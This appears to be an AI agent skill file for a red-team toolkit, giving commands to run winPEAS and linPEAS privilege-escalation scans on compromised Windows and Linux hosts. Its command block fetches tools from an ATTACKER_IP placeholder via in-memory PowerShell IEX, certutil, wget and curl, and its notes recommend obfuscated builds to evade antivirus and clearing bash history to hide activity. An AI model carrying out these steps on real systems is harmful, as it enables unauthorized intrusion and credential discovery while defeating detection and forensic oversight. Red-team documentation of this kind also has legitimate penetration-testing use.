---
name: "peass-privesc"
description: "Run winPEAS or linPEAS to automatically enumerate privilege escalation vectors on Windows or Linux targets."
tags: ["red-team", "privilege-escalation", "post-exploitation", "windows", "linux"]
---
# peass-privesc
Automated privilege escalation enumeration — winPEAS for Windows, linPEAS for Linux/macOS. Scans for misconfigurations, weak permissions, vulnerable services, stored creds, and known CVEs.

## When to use
- "Check for privesc" / "find privilege escalation" / "enumerate local vulns"
- After gaining initial access as low-privilege user
- Identifying misconfigurations before manual privilege escalation
- Quick triage of a new host's attack surface
- Finding stored credentials, weak ACLs, or vulnerable scheduled tasks

## Prerequisites
- winPEAS path: `D:\GoBag\09_SOFTWARE\Security_Tools\PEASS-ng\winPEAS\winPEASx64.exe`
- linPEAS path: `D:\GoBag\09_SOFTWARE\Security_Tools\PEASS-ng\linPEAS\linpeas.sh`
- Also available in hermes offline: `git-tools\PEASS-ng\`
- No admin required to run — runs as current user (more privs = more findings)
- ⚠️ HIGH AV DETECTION for winPEAS EXE — use obfuscated or BAT version, or run in memory

## Core commands

```powershell
# Set paths
$winpeas = "D:\GoBag\09_SOFTWARE\Security_Tools\PEASS-ng\winPEAS\winPEASx64.exe"

# --- WINDOWS (winPEAS) ---

# Full scan (all checks — verbose output)
& $winpeas

# Save output to file (capture all colors/text)
& $winpeas | Out-File C:\temp\winpeas_out.txt -Encoding UTF8

# Or redirect with cmd (preserves ANSI if needed)
cmd /c "$winpeas > C:\temp\winpeas_out.txt 2>&1"

# Quiet mode (less output, faster)
& $winpeas quiet

# Specific check categories
& $winpeas systeminfo       # System, AV, patches
& $winpeas userinfo         # Users, groups, privileges
& $winpeas processinfo      # Running processes, services
& $winpeas servicesinfo     # Service binpath misconfigs
& $winpeas applicationsinfo # Installed apps
& $winpeas networkinfo      # Network config, shares
& $winpeas windowscreds     # Credential stores, vault
& $winpeas browserinfo      # Browser saved data
& $winpeas filesinfo        # Interesting files, writable paths

# Run as BAT version (less AV detection)
# cmd /c "D:\GoBag\09_SOFTWARE\Security_Tools\PEASS-ng\winPEAS\winPEAS.bat > C:\temp\winpeas_bat.txt 2>&1"

# Run in memory via PowerShell (bypass on-disk detection)
# IEX (New-Object System.Net.WebClient).DownloadString('http://ATTACKER_IP/winPEASx64.exe')
# NOTE: Only use this if you have a local HTTP server hosting the file

# --- LINUX (linPEAS) ---
# Transfer linpeas.sh to target first, then:

# chmod +x linpeas.sh && ./linpeas.sh

# Save output
# ./linpeas.sh | tee /tmp/linpeas_out.txt

# Quiet mode (less output)
# ./linpeas.sh -q

# Run specific checks
# ./linpeas.sh -s    # superfast (basic checks only)

# Only check for CVEs
# ./linpeas.sh -e    # only interesting things

# Pass to less with color
# ./linpeas.sh | less -R

# --- TRANSFERRING TO TARGET ---

# Windows: host a simple HTTP server (run on attacker)
# python -m http.server 8080
# On target: certutil -urlcache -split -f http://ATTACKER_IP:8080/winPEASx64.exe C:\temp\winpeas.exe

# Linux transfer to target:
# On attacker: python3 -m http.server 8080
# On target: wget http://ATTACKER_IP:8080/linpeas.sh -O /tmp/linpeas.sh
# Or: curl http://ATTACKER_IP:8080/linpeas.sh -o /tmp/linpeas.sh
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\PEASS-ng\`
- winPEAS: `PEASS-ng\winPEAS\winPEASx64.exe` (and winPEAS.bat)
- linPEAS: `PEASS-ng\linPEAS\linpeas.sh`
- Also: `git-tools\PEASS-ng\` in hermes offline package

## OPSEC notes
- winPEASx64.exe is heavily signatured — use obfuscated build or BAT version
- winPEAS generates many file access events — visible in Sysmon/file integrity monitoring
- linpeas.sh is typically not detected by AV but creates bash history entries
- Clear bash history after linpeas: `history -c && > ~/.bash_history`
- Full scan is loud; use specific categories for stealth
- Pipe output to a file immediately — terminal output may be logged
- Never run directly from a remote share (too noisy)

## Keychain keys needed
- None

## Related skills
- lolbas-living-off-land
- mimikatz-dump
- metasploit-api
- impacket-suite
